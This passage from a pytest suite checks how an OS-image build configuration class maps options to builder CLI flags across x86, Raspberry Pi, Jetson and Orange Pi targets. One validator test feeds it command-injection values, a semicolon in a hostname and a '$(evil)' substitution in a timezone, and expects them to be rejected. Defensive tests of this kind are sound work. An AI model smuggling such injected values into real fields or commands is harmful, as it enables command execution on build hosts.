    # x86 accepts the same four infra slugs (issue #265: build-x86-host-stage4.sh:179
    # SELECTABLE_OPTIONAL_SERVICES; buildGate [rpi5, x86] on every infra row). This
    # clause used to pin `"tor" not in x86` — the premise "x86 keeps dedicated flags
    # INSTEAD" was stale: tor's flag still wins on x86 (_service_channel), but the
    # catalogue is what makes anubis / workloadConsole / egress-vpn reachable there.
    assert set(INFRA_SERVICES_CHOICES) <= set(OPTIONAL_SERVICES_BY_PLATFORM["x86"])
    assert OPTIONAL_SERVICES_BY_PLATFORM["x86"] == OPTIONAL_SERVICES_BY_PLATFORM["rpi5"]


def test_g15_rpi5_tor_via_optional_services():
    args = ImageConfig(mode="mesh", role="frontend", platform="rpi5", tailscale=True,
                       optional_services=["akkoma", "tor"]).to_cli_args()
    assert ("--optional-services", "akkoma tor") in pairs(args)


# ---- G21/G22: composable --capable and --unaffiliated ---------------------------

def test_g21_capable_composes_onto_any_client_role():
    args = ImageConfig(mode="cloud", role="laptop", platform="x86", tailscale=True, sso=True,
                       capable=True).to_cli_args()
    assert "--capable" in args


def test_g22_unaffiliated_composable_flag():
    args = ImageConfig(mode="standalone", role="standalone-thin", platform="x86",
                       unaffiliated=True).to_cli_args()
    assert "--unaffiliated" in args
    # composing unaffiliated suppresses the brand plane + bundle pair like the role does
    for flag in ("--brand", "--with-tailscale", "--no-tailscale", "--with-sso", "--no-sso",
                 "--bundle-source", "--no-bundle-source"):
        assert flag not in args


def test_g22_dedicated_role_does_not_double_emit_unaffiliated():
    # the role id presets it in the builder's own switch; no flag needed
    args = ImageConfig(mode="standalone", role="standalone-unaffiliated", platform="x86",
                       bundle_source=False).to_cli_args()
    assert "--unaffiliated" not in args


def test_g22_composable_unaffiliated_conflicts_with_cloud_mode():
    with pytest.raises(ValueError, match="unaffiliated"):
        ImageConfig(mode="cloud", role="laptop", platform="x86", tailscale=True,
                    unaffiliated=True).to_cli_args()


# ---- G23/G24: artifact selection ------------------------------------------------

def test_g23_x86_artifact_selection():
    args = ImageConfig(mode="standalone", role="standalone-thick", platform="x86",
                       build_img="off", live_iso="on", installer_iso=True,
                       build_tar="off", skip_iso=True).to_cli_args()
    assert "--no-img" in args and "--live-iso" in args and "--installer-iso" in args
    assert "--no-tar" in args and "--skip-iso" in args


def test_g24_rpi5_artifact_selection():
    args = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                       build_iso=True, sd_only=True, build_tar="off").to_cli_args()
    assert "--iso" in args and "--sd-only" in args and "--no-tar" in args


def test_g24_jetson_and_frite_artifacts():
    j = ImageConfig(mode="mesh", role="edge-ai", platform="jetson", tailscale=True,
                    build_img="off", image_only=True).to_cli_args()
    assert "--no-img" in j and "--image-only" in j
    f = ImageConfig(mode="cloud", role="frite", platform="frite", image_only=True).to_cli_args()
    assert "--image-only" in f
    # frite has no --img/--no-img/--iso
    for flag in ("--img", "--no-img", "--iso", "--sd-only"):
        assert flag not in f


# ---- G25/G26: grow + host identity ----------------------------------------------

@pytest.mark.parametrize("platform,role,mode", [("x86", "standalone-thick", "standalone"),
                                                ("rpi5", "backend", "mesh"),
                                                ("frite", "frite", "cloud"),
                                                ("jetson", "edge-ai", "mesh")])
def test_g25_grow_on_every_platform(platform, role, mode):
    args = ImageConfig(mode=mode, role=role, platform=platform, grow="fill").to_cli_args()
    assert ("--grow", "fill") in pairs(args)


@pytest.mark.parametrize("platform,role,mode", [("x86", "standalone-thick", "standalone"),
                                                ("rpi5", "backend", "mesh"),
                                                ("frite", "frite", "cloud")])
def test_g26_hostname_timezone_user(platform, role, mode):
    args = ImageConfig(mode=mode, role=role, platform=platform,
                       hostname="node01", timezone="America/New_York",
                       user="operator").to_cli_args()
    p = pairs(args)
    assert ("--hostname", "node01") in p
    assert ("--timezone", "America/New_York") in p
    assert ("--user", "operator") in p


def test_g26_bad_hostname_and_timezone_rejected():
    with pytest.raises(ValueError):
        ImageConfig(hostname="bad;host").to_cli_args()
    with pytest.raises(ValueError):
        ImageConfig(timezone="Region/$(evil)").to_cli_args()


# ---- G27/G28: node fallback creds (SECRET) + ARM local-user un-gating ------------

def test_g27_node_fallback_creds_secret_and_x86_only():
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                       user_password="up", root_password="rp").to_cli_args()
    assert ("--user-password", "up") in pairs(args)
    assert ("--root-password", "rp") in pairs(args)
    # rpi5 does NOT get them (deprecated no-ops there)
    r = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                    user_password="up", root_password="rp").to_cli_args()
    assert "--user-password" not in r and "--root-password" not in r


def test_g27_node_creds_never_persisted(tmp_path):
    cfg = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                      user_password="uPw7xQ", root_password="rPw9kL")
    path = tmp_path / "c.json"
    warnings = cfg.save(str(path))
    assert len(warnings) == 2
    raw = json.loads(path.read_text(encoding="utf-8"))
    assert raw["user_password"] == "" and raw["root_password"] == ""
    blob = path.read_text(encoding="utf-8")
    assert "uPw7xQ" not in blob and "rPw9kL" not in blob


def test_secret_fields_include_node_creds():
    # extra_local_passes: the Desktop step's extra accounts' first-login passwords
    assert set(SECRET_FIELDS) == {"local_pass", "luks_pass", "user_password", "root_password",
                                  "extra_local_passes"}


def test_g28_arm_local_user_without_standalone():
    # renamed account, no --standalone
    args = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                       local_user="alice", local_pass="pw").to_cli_args()
    assert ("--local-user", "alice") in pairs(args)
    assert ("--local-pass", "pw") in pairs(args)
    assert "--standalone" not in args
    # default account name with no password + no standalone stays quiet (existing goldens)
    quiet = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True).to_cli_args()
    assert "--local-user" not in quiet


# ---- G29/G30: version pins + image stamps ---------------------------------------

@pytest.mark.parametrize("platform,role,mode", [("x86", "omnibus", "mesh"),
                                                ("rpi5", "backend", "mesh"),
                                                ("frite", "frite", "cloud")])
def test_g29_version_pins_and_skip_tailscale(platform, role, mode):
    args = ImageConfig(mode=mode, role=role, platform=platform, tailscale=True,
                       headscale_version="0.23.0", tailscale_version="1.62.0",
                       skip_tailscale=True).to_cli_args()
    p = pairs(args)
    assert ("--headscale-version", "0.23.0") in p
    assert ("--tailscale-version", "1.62.0") in p
    assert "--skip-tailscale" in args


@pytest.mark.parametrize("platform", sorted(BUILDER_SCRIPTS))
def test_headscale_public_derp_opt_in_every_builder(platform):
    """The public Tailscale DERP map is an OPT-IN (docs/HEADSCALE-DERP.md): off by
    default on every platform, emitted as --headscale-public-derp when set, and the
    builder that receives it really parses that exact flag."""
    off = ImageConfig(mode="mesh", role="omnibus", platform=platform).to_cli_args()
    on = ImageConfig(mode="mesh", role="omnibus", platform=platform,
                     headscale_public_derp=True).to_cli_args()
    assert "--headscale-public-derp" not in off
    assert on.count("--headscale-public-derp") == 1
    builder = os.path.join(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
                           BUILDER_SCRIPTS[platform])
    with open(builder, encoding="utf-8") as fh:
        src = fh.read()
    assert "--headscale-public-derp) HEADSCALE_PUBLIC_DERP=true" in src, builder


def test_g30_version_all_release_tag_on_the_cluster_tree_builders():
    # --release-tag is the tag an ENV=prod build pins first-party :dev images to
    # (scripts/_prod-gate-lib.sh). x86, rpi5 and the Orange Pi NODE roles bake a
    # cluster tree and parse it; the builders with no cluster tree do not.
    x = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                    version="2026.07", release_tag="rc1").to_cli_args()
    assert ("--version", "2026.07") in pairs(x)
    assert ("--release-tag", "rc1") in pairs(x)
    r = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                    version="2026.07", release_tag="rc1").to_cli_args()
    assert ("--version", "2026.07") in pairs(r)
    assert ("--release-tag", "rc1") in pairs(r)
    assert r.count("--release-tag") == 1
    for plat, role, ram in (("orangepi5", "pki", "8"), ("orangepi4-lts", "frontend", "4")):
        o = ImageConfig(mode="mesh", role=role, platform=plat, ram_gb=ram,
                        version="2026.07", release_tag="rc1").to_cli_args()
        assert ("--release-tag", "rc1") in pairs(o), plat
        assert o.count("--release-tag") == 1, plat
    # the Orange Pi DESKTOP builder refuses every cluster choice: never emitted there
    for plat in ("orangepi5", "orangepi4-lts"):
        d = ImageConfig(mode="cloud", role=plat, platform=plat,
                        version="2026.07", release_tag="rc1").to_cli_args()
        assert "--release-tag" not in d, plat
    for plat, role in (("frite", "frite"), ("jetson", "edge-ai")):
        n = ImageConfig(mode="mesh", role=role, platform=plat,
                        version="2026.07", release_tag="rc1").to_cli_args()
        assert ("--version", "2026.07") in pairs(n), plat
        assert "--release-tag" not in n, plat


# ---- G31/G32/G33: home extras / media / cuda+grub-theme (x86) --------------------

def test_g31_home_extras():
    args = ImageConfig(mode="standalone", role="standalone-thick", platform="x86",
                       home_seed_code_from="/seed", include_home_archive="/home.tar",
                       seed_packages_from="/pkgs.txt").to_cli_args()
    p = pairs(args)
    assert ("--home-seed-code-from", "/seed") in p
    assert ("--include-home-archive", "/home.tar") in p
    assert ("--seed-packages-from", "/pkgs.txt") in p


def test_g32_media_data_set():
    off = ImageConfig(mode="standalone", role="standalone-thick",
                      media_data="off", no_vaults=True, media_label="DATA").to_cli_args()
    assert "--no-media-data" in off and "--no-vaults" in off
    assert ("--media-label", "DATA") in pairs(off)
    on = ImageConfig(mode="standalone", role="standalone-thick", media_data="on").to_cli_args()
    assert "--media-data" in on


def test_g33_nvidia_cuda_and_grub_theme():
    args = ImageConfig(mode="standalone", role="standalone-thick",
                       nvidia_cuda=True, grub_theme="/themes/snap").to_cli_args()
    assert "--nvidia-cuda" in args
    assert ("--grub-theme", "/themes/snap") in pairs(args)


# ---- G34: force-off tri-states --------------------------------------------------

def test_g34_force_off_tristates():
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                       aide="off", tor_onion_service="off", sunshine="off",
                       character_studio="off", edge_ai_service="off").to_cli_args()
    assert "--no-aide" in args
    assert "--no-tor" in args
    assert "--no-sunshine" in args
    assert "--no-character-studio" in args
    assert "--no-edge-ai" in args


def test_g34_sunshine_tristate_client_desktop():
    # thin-desktop stream host (§8b): on/off/default on a tailnet CLIENT desktop —
    # the surface the builder actually applies it to.
    on = ImageConfig(mode="cloud", role="laptop", platform="x86", tailscale=True,
                     sunshine=True).to_cli_args()
    assert "--with-sunshine" in on
    off = ImageConfig(mode="cloud", role="laptop", platform="x86", tailscale=True,
                      sunshine="off").to_cli_args()
    assert "--no-sunshine" in off
    default = ImageConfig(mode="cloud", role="laptop", platform="x86",
                          tailscale=True).to_cli_args()
    assert "--with-sunshine" not in default and "--no-sunshine" not in default


def test_g34_tristate_bool_backcompat():
    # a plain True still means the positive path (checkbox back-compat)
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                       aide=True, tor_onion_service=True, character_studio=True).to_cli_args()
    assert "--with-aide" in args and "--with-tor" in args and "--with-character-studio" in args


def test_g34_rpi5_force_off_character_studio():
    args = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                       character_studio="off").to_cli_args()
    assert "--no-character-studio" in args


# ---- character-forge: tri-state multi-app slug (mirrors character_studio) -------

def test_character_forge_with_flag_x86():
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                       character_forge=True).to_cli_args()
    assert "--with-character-forge" in args


def test_g34_force_off_character_forge_x86():
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                       character_forge="off").to_cli_args()
    assert "--no-character-forge" in args
    assert "--with-character-forge" not in args


def test_character_forge_default_emits_nothing():
    """The never-set tri-state must emit NEITHER flag (builder default = off)."""
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86",
                       tailscale=True).to_cli_args()
    assert "--with-character-forge" not in args
    assert "--no-character-forge" not in args


def test_g34_rpi5_character_forge_tristate_both_ways():
    on = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                     character_forge=True).to_cli_args()
    off = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                      character_forge="off").to_cli_args()
    assert "--with-character-forge" in on
    assert "--no-character-forge" in off


def test_character_forge_slug_in_services_list():
    """'character-forge' is a first-class --optional-services slug too (the
    checklist path, independent of the lone tri-state flag)."""
    args = ImageConfig(mode="mesh", role="backend", platform="x86", tailscale=True,
                       optional_services=["akkoma", "character-forge"]).to_cli_args()
    assert ("--optional-services", "akkoma character-forge") in zip(args, args[1:])


# ---- edge-ai-tts: independent tri-state, NO edge-ai dependency ------------------

def test_edge_ai_tts_x86_no_edge_ai_coupling():
    """edge_ai_tts is CPU-only + self-contained — UNLIKE edge_ai_analysis it must
    NOT fold 'edge-ai' in, even though it lives in the same Edge-AI GUI grouping."""
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                       edge_ai_tts=True).to_cli_args()
    assert "--with-edge-ai-tts" in args
    assert "--with-edge-ai" not in args
    assert "--with-edge-ai-analysis" not in args


def test_edge_ai_tts_rpi5_emits():
    args = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                       edge_ai_tts=True).to_cli_args()
    assert "--with-edge-ai-tts" in args


def test_edge_ai_tts_force_off():
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                       edge_ai_tts="off").to_cli_args()
    assert "--no-edge-ai-tts" in args


# ---- G35/G36/G37: u-boot / jetson kernel-flavor / ARM kernel-board overrides -----

@pytest.mark.parametrize("platform,role", [("frite", "frite"), ("orangepi5", "orangepi5"),
                                           ("orangepizero2", "orangepizero2"),
                                           ("orangepizero2w", "orangepizero2w"),
                                           ("orangepizero3", "orangepizero3"),
                                           ("orangepi3-lts", "orangepi3-lts")])
def test_g35_uboot_chain(platform, role):
    args = ImageConfig(mode="cloud", role=role, platform=platform,
                       uboot_url="http://x/u.bin", uboot_defconfig="foo_defconfig",
                       skip_uboot=False).to_cli_args()
    assert ("--uboot-url", "http://x/u.bin") in pairs(args)
    assert ("--uboot-defconfig", "foo_defconfig") in pairs(args)
    skip = ImageConfig(mode="cloud", role=role, platform=platform, skip_uboot=True).to_cli_args()
    assert "--skip-uboot" in skip


def test_g35_uboot_never_on_rpi5_or_jetson():
    for platform, role, mode in (("rpi5", "backend", "mesh"), ("jetson", "edge-ai", "mesh")):
        args = ImageConfig(mode=mode, role=role, platform=platform, tailscale=True,
                           uboot_url="http://x").to_cli_args()
        assert "--uboot-url" not in args


def test_g36_jetson_kernel_flavor():
    args = ImageConfig(mode="mesh", role="edge-ai", platform="jetson", tailscale=True,
                       kernel_flavor="l4t").to_cli_args()
    assert ("--kernel-flavor", "l4t") in pairs(args)
    # not a jetson-only leak: rpi5 never emits it
    r = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                    kernel_flavor="l4t").to_cli_args()
    assert "--kernel-flavor" not in r


def test_g37_arm_kernel_board_overrides():
    # shared -c/-d on every ARM builder
    for platform, role, mode in (("rpi5", "backend", "mesh"), ("frite", "frite", "cloud"),
                                 ("jetson", "edge-ai", "mesh")):
        a = ImageConfig(mode=mode, role=role, platform=platform, tailscale=True,
                        cpu="cortex-a53", defconfig="foo_defconfig").to_cli_args()
        assert ("--cpu", "cortex-a53") in pairs(a)
        assert ("--defconfig", "foo_defconfig") in pairs(a)
    # rpi5-only --dtb-prefix / --kernel-img / --pcie-gen3
    r = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                    dtb_prefix="bcm2712", kernel_img="Image", pcie_gen3=True).to_cli_args()
    assert ("--dtb-prefix", "bcm2712") in pairs(r) and ("--kernel-img", "Image") in pairs(r)
    assert "--pcie-gen3" in r
    # --dtb on frite/jetson/opi5/opz2 (rpi5 uses --dtb-prefix instead)
    f = ImageConfig(mode="cloud", role="frite", platform="frite", dtb="foo.dtb").to_cli_args()
    assert ("--dtb", "foo.dtb") in pairs(f)
    assert "--dtb" not in r


# ---- G38: build plumbing --------------------------------------------------------

def test_g38_shared_plumbing_on_x86_and_arm():
    x = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                    skip_kernel=True, skip_clean=True, build_subdir="sub",
                    seed_url="http://s", distdir="/dist").to_cli_args()
    assert "--skip-kernel" in x and "--skip-clean" in x
    assert ("--build-subdir", "sub") in pairs(x) and ("--seed-url", "http://s") in pairs(x)
    assert ("--distdir", "/dist") in pairs(x)
    a = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                    skip_kernel=True, extra_packages="app-editors/vim").to_cli_args()
    assert "--skip-kernel" in a
    assert ("--extra-packages", "app-editors/vim") in pairs(a)
    # -p/--extra-packages is ARM-only; --distdir is x86-only
    assert "--extra-packages" not in x and "--distdir" not in a


# ---- G2/G40/G41: out-of-band fields never reach argv ----------------------------

def test_g2_g40_g41_never_argv():
    cfg = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                      headscale_url="https://hs.acme", pentest=True, hw_profile="framework-13")
    args = cfg.to_cli_args()
    for token in ("https://hs.acme", "framework-13", "--pentest", "--headscale-url",
                  "--hw-profile", "--pentest=1"):
        assert token not in args


def test_non_argv_fields_set():
    # headscale_url/pentest/hw_profile stay out-of-band (env passthrough / fleet knob /
    # GUI preset). superdomain STARTED here (v1 = manifest + KEYS channel) but WS-SUPER-B
    # flipped it to an emitted --superdomain (mesh-only), so it is NO LONGER here — like
    # packages_add/packages_drop (WS-BUILDER), it now lives in PLATFORM_FIELD_SUPPORT.
    # login_* (web login theme) follow the headscale_url precedent: cluster-plane data
    # carried as SNAP_THEME_CSS env / brands yaml, emitted by NO builder argv — the
    # login-ui is a Deployment the mesh SERVES, not desktop-image bytes.
    # additional_domains (ask 8/19) and configure_users (ask 20) are the newest members:
    # pure WIZARD-FLOW state recording the answers to the two mesh CHOICE screens —
    # whether the operator wants domains beyond the mesh's own cluster domain, and
    # whether they want to NAME superusers/domain users instead of accepting the
    # accounts gen-provision-keys.sh mints. Each gates its table STEP and nothing else:
    # no builder parses either, and the rows they gate reach the cluster through the mesh
    # manifest, not the argv.
    # qemu_device_tests (post-build emulated-device tests) follows the pentest
    # precedent exactly: a Studio-driven step AFTER the build
    # (tests/qemu/run-qemu-docker.sh), forwarded to the build environment as
    # HUGMESH_QEMU_E2E=1 — never a builder flag. It was called `qemu_e2e` until
    # 2026-08-26; the rename is what keeps it distinct from the PLAYWRIGHT lane
    # (tests/qemu/run-qemu-e2e.sh), a different harness the same word named.
    # login_header_*/login_footer_*/login_bg_effect (the Themes editor's web-chrome
    # half, #50 item 2) joined the login_* family: same SNAP_THEME_CSS channel
    # (literal --sd-header-*/--sd-footer-*/--sd-bg-effect tokens), never argv.
    # domain_services_reviewed (#495) is the newest, and is the same shape as
    # additional_domains: pure WIZARD-FLOW state — WHICH domains have been through
    # their per-domain Services page — read by the build/mesh-start gate and by
    # nothing else. It reaches no builder AND no manifest (both emitters filter it),
    # so a manifest is byte-identical whether or not the page was walked.
    assert set(NON_ARGV_FIELDS) == {
        "headscale_url", "pentest", "hw_profile",
        "login_primary_color", "login_secondary_color", "login_font",
        "login_font_file", "login_font_licence", "login_font_source",
        "login_theme_preset", "login_theme_mode",
        "login_header_hidden", "login_header_size", "login_header_bg",
        "login_header_text",
        "login_footer_hidden", "login_footer_size", "login_footer_bg",
        "login_footer_text",
        "login_bg_effect",
        # #654: the superbrand's shape/decoration (same channel as login_*), and the
        # brand record path, which is a Studio-side resolver until a builder parses
        # --brand-record (test_brand_record_copy_sites pins that hand-over).
        "login_style", "login_decor", "brand_record",
        "additional_domains", "configure_users", "qemu_device_tests",
        "domain_services_reviewed",
        # the pki node's LAN address + its "fixed" confirmation: the KEYS channel
        # (gen-provision-keys.sh --pki-ip), never a builder argv.
        "pki_lan_ip", "pki_lan_ip_fixed", "test_admin",
        # mesh control over Tor: the consent to mint the control onion key on this
        # computer (KEYS channel: gen-provision-keys.sh --mesh-control-onion-mint).
        "mesh_control_onion_mint"}
    # no flow flag may reach ANY builder argv, on any platform, in any mode
    for mode, role in (("mesh", "omnibus"), ("cloud", "desktop")):
        cfg = ImageConfig(mode=mode, role=role, platform="x86",
                          additional_domains=True, configure_users=True,
                          qemu_device_tests=True)
        args = cfg.to_cli_args()
        for token in ("--additional-domains", "--configure-users",
                      "additional_domains", "configure_users",
                      "--qemu-e2e", "qemu_e2e",
                      "--qemu-device-tests", "qemu_device_tests"):
            assert token not in args

    # A config saved under the PRE-2026-08-26 spelling must still arm the opt-in.
    # from_dict filters unknown keys, so without the migration the operator's choice
    # would load as False with nothing said — the failure mode the `games` migration
    # beside it exists to prevent.
    migrated = ImageConfig.from_dict({"mode": "mesh", "role": "omnibus",
                                      "platform": "x86", "qemu_e2e": True})
    assert migrated.qemu_device_tests is True
    assert not hasattr(migrated, "qemu_e2e")
    # ...and an explicit NEW-name value wins over a stale old one.
    both = ImageConfig.from_dict({"mode": "mesh", "role": "omnibus",
                                  "platform": "x86", "qemu_e2e": True,
                                  "qemu_device_tests": False})
    assert both.qemu_device_tests is False
    # and none of them appear in the capability table (they are not "silently dropped")
    for f in NON_ARGV_FIELDS:
        assert f not in PLATFORM_FIELD_SUPPORT
    # superdomain + extra_packages + the now-emitted packages_add/packages_drop are
    # DIFFERENT, emitted fields — all must be in the table, none in the out-of-band set.
    for f in ("superdomain", "extra_packages", "packages_add", "packages_drop"):
        assert f in PLATFORM_FIELD_SUPPORT and f not in NON_ARGV_FIELDS


# ═══════════════════════════════════════════════════════════════════════════════
# PLATFORM_FIELD_SUPPORT — asserted against REAL emission so it cannot drift.
# A field is "supported" on a platform iff setting it changes that platform's argv.
# ═══════════════════════════════════════════════════════════════════════════════

_PROBE_PLATFORMS = ("x86", "rpi5", "frite", "jetson", "orangepi5", "orangepizero2",
                    "orangepizero2w", "orangepizero3", "orangepi3-lts", "orangepi4-lts")

# baseline valid config per platform, chosen so every field that CAN emit does emit
# (x86 uses a cloud CLIENT role so the cluster/person plane is live).
_BASELINES = {
    "x86": dict(mode="cloud", role="desktop", platform="x86"),
    "rpi5": dict(mode="mesh", role="backend", platform="rpi5"),
    "frite": dict(mode="cloud", role="frite", platform="frite"),
    "jetson": dict(mode="mesh", role="edge-ai", platform="jetson"),
    "orangepi5": dict(mode="cloud", role="orangepi5", platform="orangepi5"),
    "orangepizero2": dict(mode="cloud", role="orangepizero2", platform="orangepizero2"),
    "orangepizero2w": dict(mode="cloud", role="orangepizero2w", platform="orangepizero2w"),
    "orangepizero3": dict(mode="cloud", role="orangepizero3", platform="orangepizero3"),
    "orangepi3-lts": dict(mode="cloud", role="orangepi3-lts", platform="orangepi3-lts"),
    "orangepi4-lts": dict(mode="cloud", role="orangepi4-lts", platform="orangepi4-lts"),
}

# field -> overrides that make a supporting builder's argv change. Multi-key entries
# supply a prerequisite (e.g. egress_vpn_locked needs egress_vpn). "unaffiliated" is
# probed separately (it needs a standalone baseline). Everything else in the table is
# here — a coverage assertion below guarantees that.
_FIELD_PROBE = {
    "brand": {"brand": "acme"}, "brand_title": {"brand_title": "Acme Co"},
    "org": {"org": "Acme-Org"}, "brand_profile": {"brand_profile": "/tmp/brand.conf"},
    "hostname": {"hostname": "myhost"}, "timezone": {"timezone": "America/New_York"},
    "user": {"user": "bob"},
    "cluster_domain": {"cluster_domain": "acme.example"},
    "games_domain": {"games_domain": "games.acme.example"},
    "release_state": {"release_state": "public"}, "person_role": {"person_role": "admin"},
    "domains": {"domains": [Domain(name="probe.example")]},
    "local_user": {"local_user": "alice"}, "local_pass": {"local_pass": "pw"},
    "local_admin": {"local_pass": "pw", "local_admin": True},
    "user_password": {"user_password": "pw"}, "root_password": {"root_password": "pw"},
    "standalone": {"standalone": True}, "capable": {"capable": True},
    # tailscale/sso are MODE-AWARE tri-states: the cloud/mesh baselines resolve
    # the never-set "" to ON, so probing True would be a no-op — probe the
    # EXPLICIT False (the GUI's unchecked box), which flips every supporting
    # platform's emission (--no-tailscale/--no-sso on x86; --skip-mesh on ARM).
    "tailscale": {"tailscale": False}, "sso": {"sso": False},
    "headscale_version": {"headscale_version": "0.23"},
    "tailscale_version": {"tailscale_version": "1.60"},
    "skip_tailscale": {"skip_tailscale": True},
    "headscale_public_derp": {"headscale_public_derp": True},
    "gpu_driver": {"gpu_driver": "nvidia"}, "nvidia_cuda": {"nvidia_cuda": True},
    "kernel_builtin": {"kernel_builtin": True},
    "enable_wifi": {"enable_wifi": True}, "enable_bluetooth": {"enable_bluetooth": True},
    "linux_firmware": {"linux_firmware": False}, "extra_drivers": {"extra_drivers": "bt-uart,camera-mipi"},
    "theme": {"theme": "dark"}, "branding_dir": {"branding_dir": "/tmp/b"},
    "wallpaper": {"wallpaper": "/tmp/w.png"}, "grub_background": {"grub_background": "/tmp/g.png"},
    "grub_theme": {"grub_theme": "/tmp/gt"}, "login_background": {"login_background": "/tmp/l.png"},
    "brand_logo": {"brand_logo": "/tmp/logo.png"}, "accent_color": {"accent_color": "#123456"},
    "color_scheme": {"color_scheme": "dark"}, "brand_locked": {"brand_locked": True},
    "egress_vpn": {"egress_vpn": "/tmp/e.ovpn"},
    "egress_vpn_locked": {"egress_vpn": "/tmp/e.ovpn", "egress_vpn_locked": True},
    "proxy_stack": {"proxy_stack": "on"}, "snort": {"snort": False}, "aide": {"aide": True},
    "root_login": {"root_login": "yes"},
    "edge_ai_service": {"edge_ai_service": True},
    "edge_ai_runtime": {"edge_ai_service": True, "edge_ai_runtime": "vllm"},
    "edge_ai_models": {"edge_ai_service": True, "edge_ai_models": "llama3"},
    "edge_ai_model_default": {"edge_ai_service": True, "edge_ai_model_default": "llama3"},
    "edge_ai_analysis": {"edge_ai_analysis": True},
    "edge_ai_assistant": {"edge_ai_assistant": True},
    "edge_ai_tts": {"edge_ai_tts": True},
    "tor_onion_service": {"tor_onion_service": True},
    # thin-desktop stream host (§8b): plain on tri-state; the builder warn-drops
    # it on inapplicable roles, so the probe needs no client role.
    "sunshine": {"sunshine": True},
    "character_studio": {"character_studio": True},
    "character_forge": {"character_forge": True},
    # mesh-node identity provider (I6): the casdoor default emits NOTHING, so every
    # probe is the minimal VALID external combo (multi-key prerequisite entries,
    # like egress_vpn_locked) — emission on x86 + rpi5 only.
    "idp": {"idp": "oidc", "idp_issuer": "https://idp.example",
            "idp_client_id": "probe-client"},
    "idp_issuer": {"idp": "oidc", "idp_issuer": "https://idp.example",
                   "idp_client_id": "probe-client"},
    "idp_client_id": {"idp": "oidc", "idp_issuer": "https://idp.example",
                      "idp_client_id": "probe-client"},
    "idp_jwks": {"idp": "oidc", "idp_issuer": "https://idp.example",
                 "idp_client_id": "probe-client",
                 "idp_jwks": "https://idp.example/keys"},
    # mesh secrets store (#224): the empty address emits NOTHING (byte-identity), so
    # every probe supplies one — the two path overrides are multi-key entries riding
    # it, like egress_vpn_locked. Emission on the x86 + rpi5 node builders only.
    "vault_addr": {"vault_addr": "https://vault.example:8200"},
    # the EXTERNAL address (#335) is the same multi-key shape: it needs the internal
    # one (nothing is emitted without it) and must DIFFER from it (vault_field_error).
    "vault_external_addr": {"vault_addr": "https://vault.example:8200",
                            "vault_external_addr": "https://vault.example.net:8200"},
    "optional_services": {"optional_services": ["akkoma"]},
    # the anubis tri-state (#384) has no flag of its own: it rides --optional-services
    # as the `-anubis` token, so the probe needs only the force-off to show a difference.
    "anubis": {"anubis": "off"},
    "exclude_services": {"exclude_services": ["games"]},
    "enable_games": {"enable_games": True},
    # managed backing services (I8/M2): the EMPTY default emits nothing (byte-identity),
    # so the probe supplies a tier-1/2 id=endpoint that fields --managed-service on the
    # two node builders (x86 + rpi5) only. Mirrors flag-coverage.sh's SAMPLES entry.
    "managed_services": {"managed_services": {"kafka": "msk-broker:9098"}},
    "desktop": {"desktop": "thin"}, "steam": {"steam": "native"},
    "media_data": {"media_data": "off"}, "media_label": {"media_label": "DATA"},
    "no_vaults": {"no_vaults": True},
    "encrypt_root": {"encrypt_root": True}, "luks_pass": {"luks_pass": "pw"},
    "unlock_keyfile": {"unlock_keyfile": "boot"}, "unlock_yubikey": {"unlock_yubikey": "login"},
    "secure_boot": {"secure_boot": "off"}, "keys_usb": {"keys_usb": "/tmp/keys"},
    "secureboot_key": {"secureboot_key": "/tmp/k.pem"},
    "secureboot_cert": {"secureboot_cert": "/tmp/c.pem"},
    "home_mode": {"home_mode": "adopt"}, "home_device": {"home_device": "LABEL=HOME"},
    "home_backup": {"home_backup": "auto"}, "home_encrypted": {"home_encrypted": True},
    "home_seed_code": {"home_seed_code": "repos"},
    "home_seed_code_from": {"home_seed_code_from": "/tmp/seed"},
    "include_home_archive": {"include_home_archive": "/tmp/home.tar"},
    "seed_packages_from": {"seed_packages_from": "/tmp/pkgs"},
    "installer_ui": {"installer_ui": "cli"}, "cached": {"cached": False},
    "live_toram": {"live_toram": False}, "bundle_source": {"bundle_source": True},
    "build_img": {"build_img": "off"}, "live_iso": {"live_iso": "on"},
    "installer_iso": {"installer_iso": True}, "build_tar": {"build_tar": "off"},
    "skip_iso": {"skip_iso": True}, "build_iso": {"build_iso": True},
    "sd_only": {"sd_only": True}, "image_only": {"image_only": True},
    "grow": {"grow": "fill"}, "img_size": {"img_size": 4096},
    # ask 13 defaults these ON, so the DIFF-probe has to set them off to see the
    # flag move — the probe measures "which platforms change when this field
    # changes", and a sample equal to the default changes nothing anywhere.
    "compress": {"compress": False}, "resume": {"resume": False},
    # compress_level (issue #233) is the inverse case: it emits NOTHING at its
    # default (9 — the level every builder hardcoded before --compress-level
    # existed), so the probe must set a NON-default level to see the flag move.
    "compress_level": {"compress_level": 6},
    "cpu": {"cpu": "cortex-a53"}, "defconfig": {"defconfig": "foo_defconfig"},
